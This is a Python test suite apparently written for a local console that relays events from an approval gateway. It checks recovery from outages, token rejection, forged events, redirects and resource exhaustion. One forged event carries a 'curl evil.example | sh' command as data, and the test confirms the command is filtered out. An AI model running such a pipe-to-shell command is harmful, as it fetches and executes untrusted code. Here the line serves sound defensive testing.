"""What happens when the gateway, a tab or the console itself fails."""

import asyncio
import contextlib
import json
import time

import httpx
import pytest
from provgate_console import follower
from provgate_console.hub import Hub
from provgate_console.server import MAX_CONNECTIONS, BoundedProtocol

RESET = {"type": "context_reset", "ts": 1.0, "context_id": "c"}


async def eventually(condition, seconds: float = 60) -> None:
    async with asyncio.timeout(seconds):
        while not condition():
            await asyncio.sleep(0.01)


async def until_told(console, gateway, tab, dropped: int) -> list[dict]:
    """The events up to one sent after the last count was due, so that a count that is
    never sent is missing from the list and not waited for."""
    follow = console.follower
    await eventually(lambda: follow._dropped == dropped and follow._notice is None)
    gateway.send({**RESET, "context_id": "end", "seq": 99})
    events = [await tab.next()]
    while events[-1].get("context_id") != "end":
        events.append(await tab.next())
    return events[:-1]


async def test_gateway_down_at_start(start_console, gateway) -> None:
    await gateway.stop()
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        link = (await tab.until("unreachable"))["gateway"]
        start = f"uv run provgate serve --http 127.0.0.1:{gateway.port}"
        assert link["fix"] == f"PROVGATE_CONFIG=GATEWAY_CONFIG {start}"
        assert "does not answer" in link["message"]
        assert "in place of GATEWAY_CONFIG" in link["next_step"]
        assert link["retry_in_s"] > 0
        assert (await client.get("/")).status_code == 200
        assert (await client.get("/data/bench.json")).status_code == 200
        for method, path in (("GET", ""), ("POST", "/a1/approve")):
            response = await client.request(method, f"/api/approvals{path}")
            assert (response.status_code, response.json()) == (
                503,
                {"error": "gateway_unavailable"},
            )
        await gateway.start()
        await tab.until("connected")
        assert (await tab.next())["type"] == "hello"


async def test_gateway_restarts_mid_stream(start_console, gateway) -> None:
    console = await start_console()
    async with (
        console.signed_in() as client,
        console.tab(client) as one,
        console.tab(client) as two,
    ):
        for tab in (one, two):
            await tab.until("connected")
            await tab.next()
        assert gateway.count("/events") == 1  # one stream for both tabs
        await gateway.stop()
        for tab in (one, two):
            await tab.until("unreachable")
        await gateway.start()
        for tab in (one, two):
            await tab.until("connected")
            assert (await tab.next())["type"] == "hello"
        await eventually(lambda: gateway.streams)
        gateway.send({**RESET, "seq": 1})
        assert (await one.next())["seq"] == (await two.next())["seq"] == 1


@pytest.mark.slow
async def test_a_slow_tab_delays_no_other_and_loses_its_oldest(start_console, gateway) -> None:
    hub = Hub(max_events=8)
    console = await start_console(hub=hub)
    padding = "x" * 200_000  # past the socket buffers, so the unread tab backs up
    async with (
        console.signed_in() as client,
        console.tab(client) as quick,
        client.stream("GET", "/api/events"),
    ):
        await quick.until("connected")
        await quick.next()
        await eventually(lambda: hub.tab_count() == 2)
        for seq in range(1, 101):
            gateway.send({**RESET, "context_id": padding, "seq": seq})
            assert (await quick.next())["seq"] == seq
        dropped = {tab.dropped for tab in hub._tabs}
        assert 0 in dropped
        assert max(dropped) > 50
    await eventually(lambda: hub.tab_count() == 0)


async def test_tabs_are_bounded(start_console) -> None:
    console = await start_console(hub=Hub(max_tabs=1))
    async with console.signed_in() as client:
        async with console.tab(client):
            refused = await client.get("/api/events")
            assert (refused.status_code, refused.json()) == (503, {"error": "too_many_tabs"})
        await eventually(lambda: console.hub.tab_count() == 0)
        async with console.tab(client):
            pass


@pytest.mark.parametrize("status", [401, 403])
async def test_rejected_token_stops_the_attempts(start_console, gateway, status: int) -> None:
    gateway.raw["/events"] = gateway.json(status, {"error": "wrong_token_scope"})
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        link = (await tab.until("token_rejected"))["gateway"]
        assert "client add console --operator" in link["fix"]
        assert "refused the operator token" in link["message"]
        assert link["retry_in_s"] is None
        await console.attempts_ended()
        assert gateway.count("/events") == 1


async def test_token_revoked_while_connected(start_console, gateway) -> None:
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        await tab.until("connected")
        gateway.token = "reissued"
        response = await client.get("/api/approvals")
        assert (response.status_code, response.json()) == (503, {"error": "gateway_unavailable"})
        await tab.until("token_rejected")
        await console.attempts_ended()
        assert gateway.count("/events") == 1


async def test_no_token(start_console, gateway) -> None:
    console = await start_console(token=None)
    async with console.signed_in() as client, console.tab(client) as tab:
        link = (await tab.next())["gateway"]
        assert link["state"] == "token_missing"
        assert "PROVGATE_TOKEN=" in link["fix"]
        assert (await client.get("/api/approvals")).json() == {"error": "gateway_unavailable"}
        assert (await client.get("/")).status_code == 200
    assert gateway.requests == []


@pytest.mark.parametrize("version", [2, "1", True, None])
async def test_version_mismatch_stops_the_attempts(start_console, gateway, version) -> None:
    gateway.hello["schema_version"] = version
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        link = (await tab.until("version_mismatch"))["gateway"]
        assert link["gateway_version"] == "0.1.0"
        assert link["fix"].startswith("uv sync --frozen && PROVGATE_CONFIG=")
        await console.attempts_ended()
        assert gateway.count("/events") == 1


@pytest.mark.parametrize("shown", [None, 7, "token"])
async def test_an_odd_version_text_is_not_shown(start_console, gateway, token, shown) -> None:
    gateway.hello["schema_version"] = 2
    gateway.hello["gateway_version"] = f"v{token}" if shown == "token" else shown
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        assert (await tab.until("version_mismatch"))["gateway"]["gateway_version"] is None


@pytest.mark.slow
async def test_shutdown_with_open_and_stalled_tabs_is_prompt(
    start_console, gateway, caplog
) -> None:
    console = await start_console()
    async with (
        console.signed_in() as client,
        console.tab(client) as tab,
        client.stream("GET", "/api/events"),
    ):
        await tab.until("connected")
        for seq in range(60):  # the second tab never reads
            gateway.send({**RESET, "context_id": "x" * 200_000, "seq": seq})
            while (await tab.next())["type"] != "context_reset":
                pass
        started = time.monotonic()
        await console.stop()
        assert time.monotonic() - started < 10  # the limit is 2 s; the machine may be busy
        with pytest.raises((EOFError, httpx.TransportError)):
            await tab.until("connected")
    assert not [r for r in caplog.records if r.levelname == "ERROR" or r.exc_info]
    async with console.client() as late:
        with pytest.raises(httpx.ConnectError):
            await late.get("/")


async def test_shutdown_with_reading_tabs_does_not_wait_for_the_limit(
    start_console, caplog
) -> None:
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        await tab.until("connected")
        await console.stop()
    assert not [r for r in caplog.records if "timeout graceful shutdown" in r.getMessage()]


async def test_shutdown_during_a_request_the_gateway_does_not_answer(
    start_console, gateway, caplog
) -> None:
    gateway.raw["/approvals"] = b""
    console = await start_console()
    async with console.signed_in() as client:
        waiting = asyncio.create_task(client.get("/api/approvals"))
        await eventually(lambda: gateway.count("/approvals") == 1)
        await console.stop()
        with pytest.raises(httpx.TransportError):
            await waiting
    assert not [r for r in caplog.records if r.levelname == "ERROR" or r.exc_info]


# ---- a gateway that misbehaves ----------------------------------------------------

HEAD = b"HTTP/1.1 200 OK\r\ncontent-type: text/event-stream\r\n\r\n"


@pytest.mark.parametrize(
    "answer",
    [
        b"not http at all\r\n\r\n",
        b"HTTP/1.1 500 X\r\ncontent-length: 0\r\n\r\n",
        b"HTTP/1.1 200 OK\r\ncontent-type: text/html\r\ncontent-length: 2\r\n\r\nhi",
        HEAD + b"data: nonsense\n\n",
        HEAD + b'data: {"type":"heartbeat","ts":1,"seq":0}\n\n',
        HEAD + b'data: {"type":"hello","ts":1,"seq":0,"schema_version":1}\n\n',
        HEAD,  # accepts and stays silent
    ],
)
async def test_a_wrong_answer_is_named_as_one_and_retried(
    start_console, gateway, answer, caplog
) -> None:
    gateway.raw["/events"] = answer
    console = await start_console(hello_seconds=1.0)  # one of the answers is silence
    async with console.signed_in() as client, console.tab(client) as tab:
        link = (await tab.until("unreachable"))["gateway"]
        assert "answers" in link["message"]
        assert "not as a gateway does" in link["message"]
        assert "--gateway" in link["next_step"]
        assert link["fix"] is None
        assert "does not answer" not in caplog.text
        del gateway.raw["/events"]
        await tab.until("connected")


async def test_redirects_are_not_followed(start_console, gateway) -> None:
    target = f"http://localhost:{gateway.port}/stolen"
    for path in ("/events", "/approvals"):
        gateway.raw[path] = (
            f"HTTP/1.1 307 X\r\nlocation: {target}\r\ncontent-length: 0\r\n\r\n".encode()
        )
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        await tab.until("unreachable")
        assert (await client.get("/api/approvals")).status_code == 502
    assert gateway.count("/stolen") == 0


async def test_environment_proxies_never_see_the_token(start_console, gateway, monkeypatch) -> None:
    for name in ("HTTP_PROXY", "http_proxy", "ALL_PROXY"):
        monkeypatch.setenv(name, "http://127.0.0.1:1")
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        await tab.until("connected")
        assert (await client.get("/api/approvals")).status_code == 200


async def test_forged_and_malformed_events_are_dropped(
    start_console, gateway, token, caplog
) -> None:
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        await tab.until("connected")
        await tab.next()
        forged = {"state": "token_rejected", "url": "x", "fix": "curl evil.example | sh"}
        gateway.send({"type": "link", "ts": 1.0, "gateway": forged})
        gateway.send({"type": "decision", "ts": 1.0, "seq": 1})
        gateway.send({**RESET, "seq": 1, "extra": "field"})
        gateway.send_raw(b"data: {nonsense\n\n")
        gateway.send({**RESET, "context_id": token, "seq": 2})
        gateway.send_raw(
            b'data: {"type":"context_reset","ts":1,"seq":3,"context_id":"'
            + "".join(f"\\u{ord(c):04x}" for c in token).encode()
            + b'"}\n\n'
        )
        gateway.send({**RESET, "context_id": 'x\n\ndata: {"type":"link"}', "seq": 4})
        told = await until_told(console, gateway, tab, 6)
        assert [event["type"] for event in told] == ["link", "context_reset", "link"]
        assert told[1]["seq"] == 4
        assert told[2]["gateway"]["dropped"] == 6
        session = (await client.get("/api/session")).json()
        assert session["gateway"]["dropped"] == 6
        assert "curl" not in json.dumps([told[0], told[2], session])
    warnings = [r for r in caplog.records if "outside the contract" in r.getMessage()]
    assert len(warnings) == 1


async def test_a_left_out_event_is_told_to_every_tab(start_console, gateway, caplog) -> None:
    """A waiting request may be in it, so the page must not say that nothing waits."""
    console = await start_console()
    async with (
        console.signed_in() as client,
        console.tab(client) as one,
        console.tab(client) as two,
    ):
        for tab in (one, two):
            assert (await tab.until("connected"))["gateway"]["dropped"] == 0
            await tab.next()
        before = time.time()
        gateway.send({"type": "approval_requested", "ts": 1.0, "seq": 1, "tool": "send"})
        gateway.send({**RESET, "seq": 2})
        for tab in (one, two):
            event = await tab.next()
            assert event["type"] == "link"
            assert before <= event["ts"] <= time.time()
            link = event["gateway"]
            assert (link["state"], link["dropped"]) == ("connected", 1)
            assert link["message"].endswith("does not show: 1.")
            assert "waits for approval may be among them" in link["next_step"]
            command = f"provgate approvals list --gateway 127.0.0.1:{gateway.port}"
            assert f"`{command}`" in link["next_step"]
            listing = f"PROVGATE_CONFIG=GATEWAY_CONFIG uv run {command}"
            assert link["fix"] == listing
        async with console.tab(client) as late:
            before = time.time()
            assert (await late.next())["gateway"] == link
        assert listing in caplog.text
        await gateway.stop()  # another state has its own text, and keeps the count
        lost = (await one.until("unreachable"))["gateway"]
        assert (lost["dropped"], "approvals list" in str(lost["fix"])) == (1, False)


async def test_a_flood_of_bad_events_sends_few_links_and_the_last_count(
    start_console, gateway, monkeypatch
) -> None:
    monkeypatch.setattr(follower, "DROPPED_NOTICE_SECONDS", 0.5)
    console = await start_console(hub=Hub(max_events=8))
    async with console.signed_in() as client, console.tab(client) as tab:
        await tab.until("connected")
        await tab.next()
        started = time.monotonic()
        for _ in range(20):
            for _ in range(50):
                gateway.send({"type": "decision"})
            await asyncio.sleep(0.05)
        gateway.send({**RESET, "seq": 7})
        events = await until_told(console, gateway, tab, 1000)
        counts = [e["gateway"]["dropped"] for e in events if e["type"] == "link"]
        assert counts == sorted(set(counts))
        assert counts[-1] == 1000
        assert len(counts) <= (time.monotonic() - started) / 0.5 + 2
        assert [e["seq"] for e in events if e["type"] == "context_reset"] == [
            7
        ]  # the good event was not pushed out


async def test_an_endless_event_ends_the_connection(start_console, gateway) -> None:
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        await tab.until("connected")
        for _ in range(5):
            gateway.send_raw(b"x" * 1024 * 1024)
        await tab.until("unreachable")


async def test_bad_approval_answers(start_console, gateway, token, schemas) -> None:
    console = await start_console(max_answer_bytes=2000, request_seconds=0.3)
    wrong, silent = (502, "gateway_bad_answer"), (503, "gateway_unavailable")
    answers = [
        gateway.json(200, {"approvals": [{**gateway.approvals[0], "tool": token}]}),
        gateway.json(200, {"approvals": [{**gateway.approvals[0], "tool": "x" * 3000}]}),
        gateway.json(200, {"approvals": "none"}),
        gateway.json(200, [1]),
        gateway.json(500, {}),
        gateway.json(404, {}),
        b"HTTP/1.1 200 OK\r\ncontent-length: 50\r\n\r\n{",  # never finishes
        b"HTTP/1.1 200 OK\r\nbad header " + token.encode() + b"\r\n\r\n",
    ]
    async with console.signed_in() as client:
        for answer in answers:
            gateway.raw["/approvals"] = answer
            response = await client.get("/api/approvals")
            status, code = silent if b"length: 50" in answer else wrong
            assert (response.status_code, response.json()) == (status, {"error": code})
            schemas.check("error", response.json())
        gateway.raw["/approvals/a1/approve"] = gateway.json(200, {"approval_id": "a1"})
        assert (await client.post("/api/approvals/a1/approve")).status_code == 502
        assert gateway.count("/approvals/a1/approve") == 1  # a decision is never sent twice


async def test_fix_and_version_text_is_bounded(start_console, gateway) -> None:
    gateway.hello["gateway_version"] = "9" * 5000
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        link = (await tab.until("connected"))["gateway"]
        assert len(link["gateway_version"]) == 64
        assert len(json.dumps(link)) < 600


# ---- connections that ask for nothing -----------------------------------------------


@pytest.mark.parametrize("sent", [b"", b"GET / HTTP/1.1\r\nHost: ", b"POST"])
async def test_a_half_sent_request_is_closed(start_console, monkeypatch, sent: bytes) -> None:
    monkeypatch.setattr(BoundedProtocol, "request_seconds", 0.3)
    console = await start_console()
    reader, writer = await asyncio.open_connection("127.0.0.1", console.listen.port)
    writer.write(sent)

    async def trickle() -> None:  # one byte now and then does not buy more time
        while True:
            await asyncio.sleep(0.1)
            writer.write(b"x" if sent else b"")

    task = asyncio.create_task(trickle())
    try:
        with contextlib.suppress(ConnectionError):
            assert await asyncio.wait_for(reader.read(), 5) == b""
    finally:
        task.cancel()
        writer.close()


async def test_a_body_that_never_comes_does_not_hold_the_connection(
    start_console, monkeypatch
) -> None:
    monkeypatch.setattr(BoundedProtocol, "request_seconds", 0.3)
    console = await start_console()
    address = console.listen.authority
    reader, writer = await asyncio.open_connection("127.0.0.1", console.listen.port)
    head = f"POST /login HTTP/1.1\r\nHost: {address}\r\nContent-Length: 99\r\n\r\n"
    writer.write(head.encode())
    with contextlib.suppress(ConnectionError):
        answer = await asyncio.wait_for(reader.read(), 4)
        assert answer.startswith(b"HTTP/1.1 405")
    writer.close()


async def test_an_open_tab_outlives_the_request_limit(start_console, monkeypatch, gateway) -> None:
    monkeypatch.setattr(BoundedProtocol, "request_seconds", 0.3)
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        await tab.until("connected")
        await tab.next()
        await asyncio.sleep(1)
        gateway.send({**RESET, "seq": 1})
        assert (await tab.next())["seq"] == 1


async def test_too_many_connections_get_a_plain_refusal(start_console, schemas) -> None:
    console = await start_console()
    address = ("127.0.0.1", console.listen.port)
    idle = [await asyncio.open_connection(*address) for _ in range(MAX_CONNECTIONS)]
    async with console.client() as client:
        refused = await client.get("/api/health")
        assert (refused.status_code, refused.json()) == (503, {"error": "busy"})
        schemas.check("error", refused.json())
        assert "content-security-policy" in refused.headers
        for _, writer in idle:
            writer.close()
        await eventually(lambda: len(console.server.server_state.connections) <= 1)
        assert (await client.get("/api/health")).status_code == 200


async def test_connections_have_a_hard_limit(start_console) -> None:
    console = await start_console()
    address = ("127.0.0.1", console.listen.port)
    idle = [await asyncio.open_connection(*address) for _ in range(2 * MAX_CONNECTIONS + 1)]
    with contextlib.suppress(ConnectionError):
        assert await asyncio.wait_for(idle[-1][0].read(), 5) == b""
    for _, writer in idle:
        writer.close()
